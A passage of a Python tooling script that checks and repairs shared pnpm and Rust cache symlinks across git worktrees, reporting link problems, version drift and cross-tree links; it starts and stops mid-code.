    sanctioned = in_place_cache_sources(main)
    self_installed = in_place or in_place_install_scope(worktree)

    for src in sources:
        rel = os.path.relpath(src, main)
        dst = os.path.join(worktree, rel)

        if not os.path.lexists(dst):
            problems.append(f"missing: {rel}")
        elif not os.path.islink(dst):
            # A real dir where a link is expected has exactly one legitimate
            # reading: this worktree installed for itself. Two shapes carry it —
            # a real ROOT farm (the in-place forensic mode, arona #612) with any
            # package scope, or a real package-level `node_modules` on its own.
            # Either way the dir must be a cache source this checkout actually
            # publishes; anything real outside that set is still a duplicated
            # farm inside a worktree and keeps failing.
            if self_installed and rel in sanctioned:
                continue

            problems.append(f"not a symlink: {rel}")
        elif os.path.realpath(dst) != os.path.realpath(src) and not _same_real_file(dst, src):
            problems.append(f"wrong target: {rel} -> {os.readlink(dst)} (expected {src})")

    return problems, len(sources)


def in_place_install(worktree: str) -> bool:
    """True when the worktree's root ``node_modules`` is a REAL directory.

    That is a legitimate forensic state, not a disease: an author who really
    installed inside the worktree (arona #612 / erp #404 both ran the gates on
    a real 543) leaves a real dir where the cache link would be. ``verify``
    used to call it ``not a symlink`` and FAIL, which rejected the very state
    the evidence runs needed.

    Deliberately shallow: nothing inside a real install is inspected. Its
    ``.pnpm`` is the worktree's OWN store, so there is no cross-tree link to
    find there, and walking it would drag the whole store into every verify.
    """
    root = os.path.join(worktree, "node_modules")
    return os.path.isdir(root) and not os.path.islink(root)


def in_place_install_scope(worktree: str) -> bool:
    """True when a package-level ``node_modules`` is a REAL dir in the worktree.

    The package half of an in-place install: a `pnpm install` inside the
    worktree materializes `packages/<pkg>/node_modules` as a directory of the
    worktree's own, while the designed shared cache keeps it a symlink into the
    main checkout. Either flavor means "this worktree installs for itself",
    which is the state `verify` must not call a defect.
    """
    try:
        packages = os.scandir(os.path.join(worktree, "packages"))
    except OSError:
        return False

    with packages:
        for package in packages:
            if not package.is_dir():
                continue

            node_modules = os.path.join(package.path, "node_modules")
            if os.path.isdir(node_modules) and not os.path.islink(node_modules):
                return True

    return False


def shared_scope(scope: str, main: str, worktree: str) -> bool:
    """True when ``scope`` is the DESIGNED shared cache, not the worktree's own.

    Every worktree `wt_new.py` builds links its cache sources — the root
    `node_modules` and each `packages/<pkg>/node_modules` — to the main
    checkout's copy (AGENTS [[worktree]]). Reading through such a link yields
    the MAIN checkout's entries: their relative links resolve to the main farm,
    and that is the design, not a rewrite. Two shapes must be recognised:

    * any `node_modules` on the path from the worktree to the scope is a
      symlink into the main checkout (`packages/webui/node_modules` is a link,
      so the scope under it is the main checkout's directory);
    * the scope's realpath is itself under the main farm.

    Either way every entry in it belongs to the shared cache by construction.
    """
    scope_real = os.path.realpath(scope)
    farm = os.path.realpath(os.path.join(main, "node_modules", ".pnpm"))

    if scope_real == farm or scope_real.startswith(farm + os.sep):
        return True

    # Walk the ancestors inside the worktree looking for a linked node_modules.
    current = scope
    worktree_real = os.path.realpath(worktree)

    while True:
        parent = os.path.dirname(current)
        if os.path.basename(current) == "node_modules" and os.path.islink(current):
            target = os.path.realpath(current)
            main_real = os.path.realpath(main)
            if target == main_real or target.startswith(main_real + os.sep):
                return True

        if os.path.realpath(parent) == worktree_real or parent == current:
            return False

        current = parent


def in_place_cache_sources(main: str) -> set[str]:
    """The ``node_modules`` cache sources a checkout publishes, worktree-relative.

    ``scan_sources`` finds every ``node_modules`` MAIN carries (root and per
    workspace package) plus the ``target/*/deps`` links. When a worktree really
    installed, `pnpm` materializes exactly those ``node_modules`` as real
    directories of its own; the ``target`` caches are not part of an install and
    stay links. So the sanctioned real dirs for an in-place install are the
    ``node_modules`` sources and nothing else.
    """
    rels: set[str] = set()

    for source in scan_sources(main):
        rel = os.path.relpath(source, main)
        if os.path.basename(source) == "node_modules":
            rels.add(rel)

    return rels


def _family_link_entries(worktree: str) -> list[tuple[str, str]]:
    """``[(scope dir, member name)]`` for every ``@celestia-island/*`` entry.

    The same two layouts the version-identity check probes: a hoisted install
    keeps the scope at the worktree root, a pnpm workspace install keeps one
    under each workspace package. Unlike that check this one only needs the
    DIRECTORY ENTRIES, because what it judges is the link, not the manifest.

    The scope path is returned along with the name on purpose: whether a scope is
    a DESIGNED shared farm (``<wt>/packages/<pkg>/node_modules`` is a symlink
    into the main checkout, which is exactly what ``apply_links`` builds) or a
    worktree's own install cannot be decided from the entries alone — a
    ``scandir`` through the shared symlink lists the MAIN checkout's entries.
    ``check_cross_tree_links`` makes that call per scope; this function only
    reports what is there.
    """
    scopes = []

    # A scope is probed only when its parent `node_modules` exists. Walking
    # through the package's own symlinked `node_modules` would list the main
    # checkout's entries under a worktree path; keeping the scope path lets the
    # caller tell the two apart instead of guessing here.
    root_scope = os.path.join(worktree, "node_modules", FAMILY_SCOPE.rstrip("/"))
    if os.path.isdir(os.path.join(worktree, "node_modules")):
        scopes.append(root_scope)

    try:
        packages = sorted(os.scandir(os.path.join(worktree, "packages")), key = lambda e: e.name)
    except OSError:
        packages = []

    for package in packages:
        if package.is_dir():
            scopes.append(os.path.join(package.path, "node_modules", FAMILY_SCOPE.rstrip("/")))

    entries: list[tuple[str, str]] = []
    for scope in scopes:
        try:
            names = sorted(os.scandir(scope), key = lambda e: e.name)
        except OSError:
            continue

        for member in names:
            entries.append((scope, member.name))

    return entries


def check_cross_tree_links(worktree: str, main: str) -> list[str]:
    """CROSS-TREE-LINK lines: a family link that resolves into MAIN's ``.pnpm``.

    pnpm's verify-deps-before-run rewrites a worktree's package-level family
    links into ABSOLUTE paths into the main checkout's virtual store (erp #404
    R2: three links flipped to the main 540 store between 02:11 and 03:09
    because someone ran ``pnpm ls`` in the main checkout; the same hook family
    as ayane #91 R3 pointing links back at 537).

    VERSION-DRIFT cannot see this when both sides happen to name the SAME
    version — the numbers agree while the gates actually run on somebody else's
    tree. That tree changes the moment the main checkout is re-installed, and
    it drifts the moment the main lockfile moves, so the worktree's result stops
    being about the worktree.

    Detection is per SCOPE, because "resolves into the main farm" means two
    different things depending on whose farm it is:

    * ``<wt>/packages/<pkg>/node_modules`` is a SYMLINK into the main checkout in
      every worktree ``wt_new.py`` builds — that is the designed shared cache
      (AGENTS [[worktree]]: cache symlinks from the real main checkout). Its
      entries are the MAIN checkout's entries, and a relative link inside them
      legitimately lands in the main farm. Flagging those turns the whole
      check into noise: every fresh worktree would carry one line per family
      package and ``--strict`` would refuse every worktree in the fleet. A
      scope whose realpath is inside the main farm is DESIGNED SHARING and is
      skipped wholesale.
    * A scope that is the worktree's OWN directory (it really installed) is the
      state erp #404 R2 / ayane #91 R3 describe: the worktree has its own farm,
      and an individual entry was rewritten to point at the main one while its
      siblings still point at the worktree's own. Only there does "resolves into
      the main farm" mean the gates run on somebody else's tree.

    So: a link counts when ``realpath(link)`` is under ``<main>/node_modules/
    .pnpm/`` AND ``realpath(scope)`` is not. Read-only and lexical after
    ``realpath``; both bind-mount spellings of MAIN (``/mnt/codespace`` and
    ``/mnt/work/codespace``) collapse to the same realpath, so one comparison
    covers both.
    """
    farm = os.path.realpath(os.path.join(main, "node_modules", ".pnpm"))
    crosses: list[str] = []

    def _inside_farm(path: str) -> bool:
        return path == farm or path.startswith(farm + os.sep)

    for scope, name in _family_link_entries(worktree):
        # Designed sharing: this scope IS the main checkout's directory (or a
        # directory reached through a linked `node_modules`). Every entry here
        # belongs to the shared cache by construction, so nothing in it can be
        # a cross-tree link — its relative links are the design.
        if shared_scope(scope, main, worktree):
            continue

        link = os.path.join(scope, name)

        # Only LINES are interesting: a real directory is an in-place install,
        # and a dangling line resolves nowhere (VERSION-DRIFT reports it as a
        # dangling symlink instead — that is a different disease).
        if not os.path.islink(link):
            continue

        resolved = os.path.realpath(link)
        if _inside_farm(resolved):
            crosses.append(f"{name}: {os.path.relpath(link, worktree)} -> {resolved}")

    return crosses


# ------------------------------------------- installed-version identity (W3-1)

FAMILY_SCOPE = "@celestia-island/"

def _family_manifests(worktree: str) -> list[str]:
    """Every installed ``@celestia-island/<name>/package.json`` in this worktree.

    Two layouts are probed: a hoisted install keeps them at the worktree root,
    and a pnpm workspace install keeps a package-local copy under each workspace
    package. Every file that exists is returned — a repo carrying two reals of
    one name (a stale copy next to a fresh one) is itself a finding.
    """
    found: list[str] = []
    scopes = [os.path.join(worktree, "node_modules", FAMILY_SCOPE.rstrip("/"))]

    # Plus the deep workspace layout: pnpm hoists the `.pnpm` store and puts a
    # real (or symlinked) copy under each workspace package's node_modules.
    try:
        packages = sorted(os.scandir(os.path.join(worktree, "packages")), key = lambda e: e.name)
    except OSError:
        packages = []

    for package in packages:
        if package.is_dir():
            scopes.append(os.path.join(package.path, "node_modules", FAMILY_SCOPE.rstrip("/")))

    for scope in scopes:
        try:
            names = sorted(os.scandir(scope), key = lambda e: e.name)
        except OSError:
            continue

        for member in names:
            manifest = os.path.join(scope, member.name, "package.json")

            # `lexists` is true for a dangling link too, so the reader decides:
            # what matters is whether the manifest RESOLVES, not whether a
            # directory entry exists (R2 S2-2 — a link to nothing used to be
            # skipped by an earlier `isfile`-shaped test and read as "no drift").
            if os.path.lexists(manifest):
                found.append(manifest)

    return found

def installed_family_versions(worktree: str) -> dict[str, list[tuple[str, str]]]:
    """``{package: [(manifest path, version), ...]}`` for every family package here.

    The version read is the one a BUILD would see: ``open`` follows the symlink,
    so a link pointing at the main checkout reports the main checkout's version
    — which is exactly the divergence this check exists to surface. A dangling
    link and an unreadable manifest are reported as versions of their own rather
    than skipped: "cannot read" is not "matches".
    """
    found: dict[str, list[tuple[str, str]]] = {}

    for manifest in _family_manifests(worktree):
        name = os.path.basename(os.path.dirname(manifest))

        if not os.path.exists(manifest):
            # A dangling link: the entry is there, nothing is behind it. Report
            # it as its own state — "cannot read" is not "matches" (R2 S2-2).
            found.setdefault(name, []).append((manifest, "<dangling symlink>"))
            continue

        try:
            with open(manifest, "r", encoding = "utf-8") as handle:
                version = json.load(handle).get("version")
        except (OSError, ValueError) as exc:
            found.setdefault(name, []).append((manifest, f"<unreadable: {exc}>"))
            continue

        if isinstance(version, str) and version.strip():
            found.setdefault(name, []).append((manifest, version.strip()))
        else:
            found.setdefault(name, []).append((manifest, "<no version>"))

    return found

def lock_resolved_family_versions(worktree: str) -> dict[str, set[str]]:
    """``{package: {versions}}`` the WORKTREE's own pnpm-lock.yaml resolves.

    This is the branch's intent, not the install's state: the lockfile is a
    tracked file, so a branch that bumps a family package without its consumer
    re-installing is exactly the intermediate state this check must be able to
    see. Parsed with a narrow regex — the packages-section keys are
    ``'@celestia-island/<name>@<version>(peer)…'`` and are machine-written.
    """
    resolved: dict[str, set[str]] = {}

    try:
        with open(os.path.join(worktree, "pnpm-lock.yaml"), "r", encoding = "utf-8") as handle:
            text = handle.read()
    except OSError:
        return resolved

    for name, version in re.findall(r"'@celestia-island/([^'@]+)@([^':()]+)", text):
        # A git/link/file specifier is not a published version: `git+https…` and
        # friends say nothing about what "the same version" would mean, so they
        # are dropped rather than compared against a manifest's semver. (chest
        # depends on `arona-ui` that way; without this it reds every run.)
        if not version[:1].isdigit():
            continue

        resolved.setdefault(name, set()).add(version)

    return resolved

def check_installed_versions(worktree: str) -> list[str]:
    """VERSION-DRIFT lines: installed family version != the branch's lockfile.

    easy-hydro #190 R4 is the incident: after a re-link the verified 0.55.540
    had been replaced by the main checkout's 0.55.539, so the gates went green in
    a state that lasted only until the next install. The fingerprint (W2-6) only
    sees the MAIN lockfile change; it cannot see that a symlink points at a
    different version than the branch names.

    A package with no lockfile entry is NOT drift (a workspace dependency can be
    published-only or absent), but an installed version the lock does not name is
    reported — that is the shape the incident took. Detection is read-only: it
    never touches a link.
    """
    drifts: list[str] = []
    installed = installed_family_versions(worktree)
    resolved = lock_resolved_family_versions(worktree)

    for name, manifests in sorted(installed.items()):
        wanted = resolved.get(name)

        for manifest, version in manifests:
            # A dangling link is reported whether or not the lockfile names the
            # package: the install is broken, that is all there is to say.
            if version == "<dangling symlink>":
                drifts.append(f"@celestia-island/{name}: <dangling symlink> " f"({os.path.relpath(manifest, worktree)}) resolves to nothing — " f"re-link or re-install before trusting any build here")
                continue

            if (wanted is None) or (version in wanted):
                continue

            drifts.append(f"@celestia-island/{name}: installed {version} " f"({os.path.relpath(manifest, worktree)}) but the " f"branch lockfile resolves {', '.join(sorted(wanted))}")

    return drifts

_PRIVATE_PRUNE_DIRS = (".git", "node_modules", "target", ".venv", ".pnpm-store", ".cache")


def pnpm_lock_roots(path: str) -> list[str]:
    """Every pnpm project root under *path* (directories with a lockfile)."""
    roots: list[str] = []
    for root, dirs, files in os.walk(path):
        dirs[:] = [d for d in dirs if d not in _PRIVATE_PRUNE_DIRS]
        if "pnpm-lock.yaml" in files:
            roots.append(root)
    return sorted(roots)


def private_cache_links(path: str) -> list[str]:
    """Cache symlinks that belong to the old shared-view model.

    Any ``node_modules`` symlink at any depth is a shared dependency view.
    ``target`` itself, or ``target/*/deps`` inside it, being a symlink is the
    Rust cache view. The private model creates neither; both are refused here
    even when they happen to resolve.
    """
    problems: list[str] = []
    for root, dirs, files in os.walk(path):
        if "node_modules" in dirs or "node_modules" in files:
            candidate = os.path.join(root, "node_modules")
            if os.path.islink(candidate):
                problems.append(
                    f"{os.path.relpath(candidate, path)} -> {os.readlink(candidate)}"
                )
        dirs[:] = [d for d in dirs if d not in _PRIVATE_PRUNE_DIRS]
    target_dir = os.path.join(path, "target")
    if os.path.islink(target_dir):
        problems.append(f"target -> {os.readlink(target_dir)}")
    elif os.path.isdir(target_dir):
        for entry in sorted(os.scandir(target_dir), key=lambda e: e.name):
            if not entry.is_dir(follow_symlinks=False):
                continue
            deps = os.path.join(target_dir, entry.name, "deps")
            if os.path.islink(deps):
                problems.append(
                    f"{os.path.relpath(deps, path)} -> {os.readlink(deps)}"
                )
    return problems


def private_verify_problems(path: str, require_real_node_modules: bool = False) -> tuple[list[str], list[str]]:
    """Problems and lock roots for the per-worktree private dependency model."""
    roots = pnpm_lock_roots(path)
    problems = [f"PRIVATE-SHARED-LINK {p}" for p in private_cache_links(path)]
    if require_real_node_modules:
        for root in roots:
            node_modules = os.path.join(root, "node_modules")
            if os.path.islink(node_modules):
                continue  # already reported as PRIVATE-SHARED-LINK
            if not os.path.isdir(node_modules):
                rel = os.path.relpath(root, path) or "."
                problems.append(
                    f"PRIVATE-NODE-MODULES-MISSING {rel}: pnpm-lock.yaml root "
                    f"has no real node_modules after install"
                )
    return problems, roots


def cmd_verify_private(path: str, require_real_node_modules: bool = False) -> int:
    """Verify a worktree runs its own dependency view, not a shared link farm."""
    if not os.path.isdir(path):
        print(f"[wt-link] FAIL {path}: not a directory", file=sys.stderr)
        return 1
    problems, roots = private_verify_problems(path, require_real_node_modules)
    if problems:
        for problem in problems:
            print(f"[wt-link] VERIFY-FAIL {path}: {problem}", file=sys.stderr)
        return 1
    print(
        f"[wt-link] OK {path}: private dependency view, {len(roots)} pnpm lock "
        f"root(s), 0 shared cache link(s)"
    )
    return 0


def cmd_verify(path: str, strict: bool = False) -> int:
    """Strict entrypoint for wt_new.py / doctors: never pretends success.

    ``strict`` upgrades the warning classes to refusals: VERSION-DRIFT,
    CROSS-TREE-LINK, a live farm's stale DANGLING-DEP-LINK lines,
    WRITTEN-THROUGH-LINK, WRITTEN-THROUGH-DEEP, SHIM-INTEGRITY. The default
    is a warning on purpose: a branch that
    bumps a family package and has not been re-installed yet is a LEGITIMATE
    intermediate state, and refusing it would make every bump PR fail its own
    worktree check. The warning still exists because the same state, left
    unnoticed until the gates run, is how easy-hydro #190 R4 went green on a
    version that had already been replaced. What ``--strict`` refuses is a
    state that ships somebody else's tree — a family link resolving into the
    main checkout's ``.pnpm`` farm.

    A DEAD farm in the main checkout (every link of one node_modules dangling)
    is a refusal without ``--strict``: nothing linked to it can work.

    A worktree is refused for a dead farm only when it links to the dead
    directory; where its own copy of that directory is a real install it
    does not run on the farm, and the dead farm is reported without changing
    its exit code.

    ``IN-PLACE-INSTALL`` is a warning and not a refusal even under ``--strict``:
    a worktree that really installed (arona #612 kept this state deliberately)
    is a legitimate forensic mode, not a defect.
    """
    main, reason = classify_worktree(path)
    if main is None:
        print(f"[wt-link] FAIL {path}: {reason}", file=sys.stderr)
        return 1
    problems, total = verify_links(path, main)
    problems = main_pathologies(main) + problems
    if os.path.isfile(fingerprint_path(path)):
        # Backfill the local exclude for worktrees linked before L87 —
        # daily sweep runs this for every worktree, so the exclude
        # converges fleet-wide without touching any tree (best-effort).
        _ensure_fingerprint_excluded(path)
    for d in check_fingerprint(path, main):
        # explicit warning only; rc semantics unchanged (W2-6)
        print(f"[wt-link] FINGERPRINT-DRIFT {path}: {d} — the shared cache "
              f"farm was re-installed since this worktree was linked; "
              f"node_modules may not match the recorded lockfiles", file=sys.stderr)
    dead, partial, written_through = check_main_dep_links(main)
    deep_written = check_main_deep_links(main)
    shims = shim_integrity(main)
    for _source, d in dead:
        # a refusal for every worktree that links to this farm
        print(f"[wt-link] DANGLING-DEP-LINK {main}: {d} — every dependency "
              f"link in this node_modules of the MAIN checkout resolves "
              f"nowhere, so every worktree linked to it is broken; an install "
              f"inside a symlinked worktree rewrote the shared surface and "
              f"pointed it at a worktree that is gone. Repair in the MAIN "
              f"checkout, by whoever holds this repo's claim: "
              f"CI=true pnpm install --frozen-lockfile "
              f"(_ledger/known-env-issues.md)", file=sys.stderr)
    for d in partial:
        # warning by default; ``--strict`` upgrades it to a refusal
        print(f"[wt-link] DANGLING-DEP-LINK {main}: {d} — a dependency link "
              f"in the MAIN checkout resolves nowhere while the rest of its "
              f"node_modules is alive (a stale leftover; the package may "
              f"still resolve from higher up), or nothing in it could be "
              f"read. Repair in the MAIN checkout, by whoever holds this "
              f"repo's claim: CI=true pnpm install --frozen-lockfile",
              file=sys.stderr)
    for sh in shims:
        # warning by default; ``--strict`` upgrades it to a refusal
        print(f"[wt-link] SHIM-INTEGRITY {main}: {sh} — a package shim in the "
              f"shared farm was replaced; every worktree that links this farm "
              f"runs whatever it now does. Repair in the MAIN checkout, by "
              f"whoever holds the claim on this repo: CI=true pnpm install "
              f"--frozen-lockfile", file=sys.stderr)

    for w in written_through:
        # warning by default; ``--strict`` upgrades it to a refusal
        print(f"[wt-link] WRITTEN-THROUGH-LINK {main}: {w} — the main "
              f"checkout's farm points into a worktree: an install ran inside "
              f"a worktree whose node_modules are links to the main checkout; "
              f"removing that worktree leaves this link dangling. Repair in "
              f"the MAIN checkout, by whoever holds this repo's claim: "
              f"CI=true pnpm install --frozen-lockfile", file=sys.stderr)
    for d in deep_written:
        # warning by default; ``--strict`` upgrades it to a refusal
        print(f"[wt-link] WRITTEN-THROUGH-DEEP {main}: {d} — a node_modules "
              f"link in the MAIN checkout names a _worktree path in its raw "
              f"target: the farm was written through from a worktree, and its "
              f"own node_modules link can make realpath fold back to the main "
              f"store, so only the raw target reveals it; removing that "
              f"worktree leaves this link dangling. Repair in the MAIN "
              f"checkout, by whoever holds this repo's claim: CI=true pnpm "
              f"install --frozen-lockfile", file=sys.stderr)
    # A worktree is refused for a dead farm only when it actually LINKS to
    # the dead directory. Where its own copy is a real install it does not
    # run on that farm, so the dead farm is reported for it and nothing
    # else — whether or not the rest of it is linked.
    linked: list[tuple[str, str]] = []
    unlinked: list[str] = []
    for source, d in dead:
        dst = os.path.join(path, os.path.relpath(source, main))
        if os.path.islink(dst) and (os.path.realpath(dst) == os.path.realpath(source)
                                    or _same_real_file(dst, source)):
            linked.append((source, d))
        else:
            unlinked.append(os.path.relpath(source, main))
    problems.extend(d for _source, d in linked)
    if unlinked:
        print(f"[wt-link] NOTE {path}: the MAIN checkout's farm is dead in "
              f"{', '.join(sorted(set(unlinked)))}, but this worktree does "
              f"not link to it there (it runs on its own install) — "
              f"reported, not refused", file=sys.stderr)
    if in_place_install(path):
        # Legitimate forensic state (a real install inside the worktree), so it
        # never changes the exit code — not even under --strict.
        print(f"[wt-link] IN-PLACE-INSTALL {path}: node_modules is a real "
              f"directory, not a link to {main}; this worktree runs on its own "
              f"install (legitimate when a gate needs a version the shared farm "
              f"does not carry) — the MAIN checkout's .pnpm store is not "
              f"inspected here; the dependency links of every cache source "
              f"still are",
              file=sys.stderr)
    drifts = check_installed_versions(path)
    for d in drifts:
        # warning by default; `--strict` upgrades it to a refusal
        print(f"[wt-link] VERSION-DRIFT {path}: {d} — the branch's lockfile "
              f"and the installed (symlinked) copy disagree; a re-install or a "
              f"re-link decides the state the gates test", file=sys.stderr)
    crosses = check_cross_tree_links(path, main)
    for c in crosses:
        # warning by default; `--strict` upgrades it to a refusal
        print(f"[wt-link] CROSS-TREE-LINK {path}: {c} — pnpm "
              f"verify-deps-before-run rewrote it; the worktree's gates run on "
              f"the main checkout's farm", file=sys.stderr)
    if problems or (strict and (drifts or crosses or partial or written_through
                                or deep_written or shims)):
        for p in problems:
            print(f"[wt-link] VERIFY-FAIL {path}: {p}", file=sys.stderr)
        if strict and drifts:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(drifts)} VERSION-DRIFT "
                  f"line(s) under --strict", file=sys.stderr)
        if strict and crosses:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(crosses)} CROSS-TREE-LINK "
                  f"line(s) under --strict", file=sys.stderr)
        if strict and partial:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(partial)} "
                  f"DANGLING-DEP-LINK line(s) under --strict", file=sys.stderr)
        if strict and written_through:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(written_through)} "
                  f"WRITTEN-THROUGH-LINK line(s) under --strict", file=sys.stderr)
        if strict and deep_written:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(deep_written)} "
                  f"WRITTEN-THROUGH-DEEP line(s) under --strict", file=sys.stderr)
        if strict and shims:
            print(f"[wt-link] VERIFY-FAIL {path}: {len(shims)} "
                  f"SHIM-INTEGRITY line(s) under --strict", file=sys.stderr)
        return 1
    print(f"[wt-link] OK {path}: {total} cache link(s) verified against {main}")
    return 0


def cmd_worktree(path: str, legacy_link: bool = False) -> int:
    """Hook entrypoint: never raises, exit 0, report reasons to stderr.
    Exception: install-mutex contention exits 4 (W2-7) — racing a concurrent
    install/sweep is exactly the L52 pollution scenario the mutex prevents.

    Automatic linking is OFF. Legacy farms are repaired only when an operator
    passes ``legacy_link=True`` explicitly; the post-checkout hook no longer
    calls this in the private model."""
    if not legacy_link:
        print(
            f"[wt-link] skip {path}: automatic cache linking is disabled; "
            f"pass --legacy-link to repair an existing shared farm",
            file=sys.stderr,
        )
        return 0
    try:
        main, reason = classify_worktree(path)
        if main is None:
            print(f"[wt-link] skip {path}: {reason}", file=sys.stderr)
            return 0
    except Exception as exc:  # hook contract: never break git operations
        print(f"[wt-link] ERROR (swallowed for git safety): {exc}", file=sys.stderr)
        return 0
    lock_fd = acquire_repo_lock(main)
    if lock_fd is None:
        print(f"[wt-link] LOCK-BUSY {path}: {repo_lock_path(main)} held by a "
              f"concurrent install/sweep; refusing to touch the shared cache "
              f"farm (rc {RC_LOCK_BUSY})", file=sys.stderr)
        return RC_LOCK_BUSY
    try:
        try:
            linked, _skipped, warnings, _total = apply_links(path, main)
            for w in warnings:
                print(f"[wt-link] WARN {w}", file=sys.stderr)
            for rel in linked:
                print(f"[wt-link] linked {rel}")
            still_missing = missing_after(path, main)
            for rel in still_missing:
                print(
                    f"[wt-link] VERIFY-FAIL still missing after run: {rel}",
                    file=sys.stderr,
                )
            if linked or not os.path.lexists(fingerprint_path(path)):
                warn = write_fingerprint(path, main)
                if warn:
                    print(f"[wt-link] WARN {path}: {warn}", file=sys.stderr)
                elif linked:
                    print(f"[wt-link] fingerprint recorded for {path}")
            return 0
        except Exception as exc:  # hook contract: never break git operations
            print(f"[wt-link] ERROR (swallowed for git safety): {exc}", file=sys.stderr)
            return 0
    finally:
        os.close(lock_fd)


def active_build_worktrees() -> set[str]:
    """Worktrees appearing in pnpm/vite/cargo/rustc process arguments."""
    out: set[str] = set()
    try:
        ps = subprocess.run(
            ["ps", "-eo", "args"], capture_output=True, text=True, timeout=15
        )
        for line in ps.stdout.splitlines():
            if not any(t in line for t in ("pnpm", "vite", "cargo", "rustc")):
                continue
            for token in line.split():
                if token.startswith(PREFIX) and token.count(os.sep) == WORKTREE_SEPS:
                    out.add(token.rstrip("/"))
    except (OSError, subprocess.TimeoutExpired):
        pass
    return out


def _sweep_private_report(log_path: str) -> int:
    """Read-only fleet report for the private model; no links are written."""
    lines: list[str] = []
    worktree_count = 0
    legacy = 0
    lock_total = 0
    for repo in sorted(os.listdir(PREFIX)):
        repo_dir = os.path.join(PREFIX, repo)
        if not os.path.isdir(repo_dir):
            continue
        for slug in sorted(os.listdir(repo_dir)):
            wt = os.path.join(repo_dir, slug)
            if not os.path.isdir(wt) or wt.count(os.sep) != WORKTREE_SEPS:
                continue
            worktree_count += 1
            main, reason = classify_worktree(wt)
            if main is None:
                lines.append(f"SKIP({reason}): {wt}")
                continue
            _problems, roots = private_verify_problems(wt, False)
            lock_total += len(roots)
            link_problems = private_cache_links(wt)
            if link_problems:
                legacy += 1
                lines.append(
                    f"LEGACY-LINK {wt}: {len(link_problems)} cache symlink(s); "
                    f"private migration not done"
                )
            else:
                lines.append(f"OK {wt}: private-safe ({len(roots)} pnpm lock root(s))")
    lines.insert(0, f"== wt-link sweep (private read-only): {worktree_count} candidate worktrees ==")
    lines.append(
        f"== sweep complete: {legacy} legacy-link worktree(s), {lock_total} pnpm lock "
        f"root(s); automatic linking disabled (use --legacy-link to repair old farms) =="
    )
    text = "\n".join(lines) + "\n"
    try:
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(text)
    except OSError as exc:
        print(f"[wt-link] WARN cannot write log {log_path}: {exc}", file=sys.stderr)
    print(text, end="")
    return 0


def cmd_sweep(log_path: str, refresh_fingerprint: bool = False, legacy_link: bool = False) -> int:
    if not legacy_link:
        return _sweep_private_report(log_path)
    lines: list[str] = []
    failures = 0
    lock_busy = 0
    active = active_build_worktrees()
    by_repo: list[tuple[str, list[str]]] = []
    worktree_count = 0
    for repo in sorted(os.listdir(PREFIX)):
        repo_dir = os.path.join(PREFIX, repo)
        if not os.path.isdir(repo_dir):
            continue
        lanes = [
            os.path.join(repo_dir, slug)
            for slug in sorted(os.listdir(repo_dir))
            if os.path.isdir(os.path.join(repo_dir, slug))
            and os.path.join(repo_dir, slug).count(os.sep) == WORKTREE_SEPS
        ]
        if lanes:
            by_repo.append((repo, lanes))
            worktree_count += len(lanes)
    lines.append(f"== wt-link sweep: {worktree_count} candidate worktrees ==")
    for _repo, lanes in by_repo:
        # classify read-only first, then take the per-main install mutex (W2-7)
        by_main: dict[str, list[str]] = {}
        for wt in lanes:
            main, reason = classify_worktree(wt)
            if main is None:
                lines.append(f"SKIP({reason}): {wt}")
                continue
            by_main.setdefault(main, []).append(wt)
        for main in sorted(by_main):
            wts = by_main[main]
            lock_fd = acquire_repo_lock(main)
            if lock_fd is None:
                lock_busy += len(wts)
                lines.append(
                    f"LOCK-BUSY {main}: {repo_lock_path(main)} held by a "
                    f"concurrent install/sweep; {len(wts)} worktree(s) "
                    f"skipped this run"
                )
                continue
            try:
                for wt in wts:
                    if wt in active:
                        lines.append(f"SKIP(active build): {wt}")
                        continue
                    # L87 backfill (2026-11-03): converges the local exclude
                    # for worktrees linked before the exclude existed — under
                    # the repo flock, once per worktree with a fingerprint.
                    if os.path.isfile(fingerprint_path(wt)):
                        _ensure_fingerprint_excluded(wt)
                    linked, skipped, warnings, total = apply_links(wt, main)
                    for w in warnings:
                        lines.append(f"WARN {wt}: {w}")
                    missing = missing_after(wt, main)
                    if missing:
                        failures += 1
                        for rel in missing:
                            lines.append(f"VERIFY-FAIL {wt}: still missing {rel}")
                    else:
                        state = f"linked {len(linked)}, preexisting {len(skipped)}"
                        lines.append(f"OK {wt}: {state} of {total} sources, verified")
                    if refresh_fingerprint or linked:
                        warn = write_fingerprint(wt, main)
                        if warn:
                            lines.append(f"WARN {wt}: {warn}")
                        else:
                            verb = "refreshed" if refresh_fingerprint else "recorded"
                            lines.append(f"FINGERPRINT {verb} {wt}")
            finally:
                os.close(lock_fd)
    summary = (
        f"== sweep complete: {failures} worktree(s) with verification failures"
        + (f", {lock_busy} lock-busy skipped" if lock_busy else "")
        + " =="
    )
    lines.append(summary)
    text = "\n".join(lines) + "\n"
    try:
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(text)
    except OSError as exc:
        print(f"[wt-link] WARN cannot write log {log_path}: {exc}", file=sys.stderr)
    print(text, end="")
    if lock_busy:
        return RC_LOCK_BUSY
    return 1 if failures else 0


def _inside_farm_helper(main: str, link: str) -> bool:
    """Test seam: does ``link`` resolve under ``<main>/node_modules/.pnpm``?

    Mirrors ``check_cross_tree_links``' predicate so a fixture can assert that
    the shape it built is the one the check is supposed to speak about — without
    that witness a lane can pass by being vacuous (nothing to flag).
    """
    farm = os.path.realpath(os.path.join(main, "node_modules", ".pnpm"))
    resolved = os.path.realpath(link)
    return resolved == farm or resolved.startswith(farm + os.sep)


# ---------------------------------------------------------------- self-test

def _selftest_main_of(wt: str) -> str:
    """The MAIN checkout a selftest worktree links to: its git common dir,
    with one trailing ``/.git`` removed as a suffix, never as a character set."""
    import subprocess
    common = subprocess.run(['git', 'rev-parse', '--path-format=absolute', '--git-common-dir'],
                               cwd=wt, capture_output=True, text=True, check=True).stdout.strip()
    return common[:-5] if common.endswith('/.git') else common


def _shim_integrity_selftest(scratch: str, wt: str, check) -> int:
    """The shapes ``shim_integrity`` must pass and must catch, on a store-true
    fixture; each shape is one host ``check`` so it counts. Returns the number
    that failed (the host tally carries them too)."""
    from contextlib import redirect_stderr
    DQ = chr(34); SQ = chr(39); NL = chr(10)
    fails = 0
    main = os.path.join(scratch, 'shimrepo')
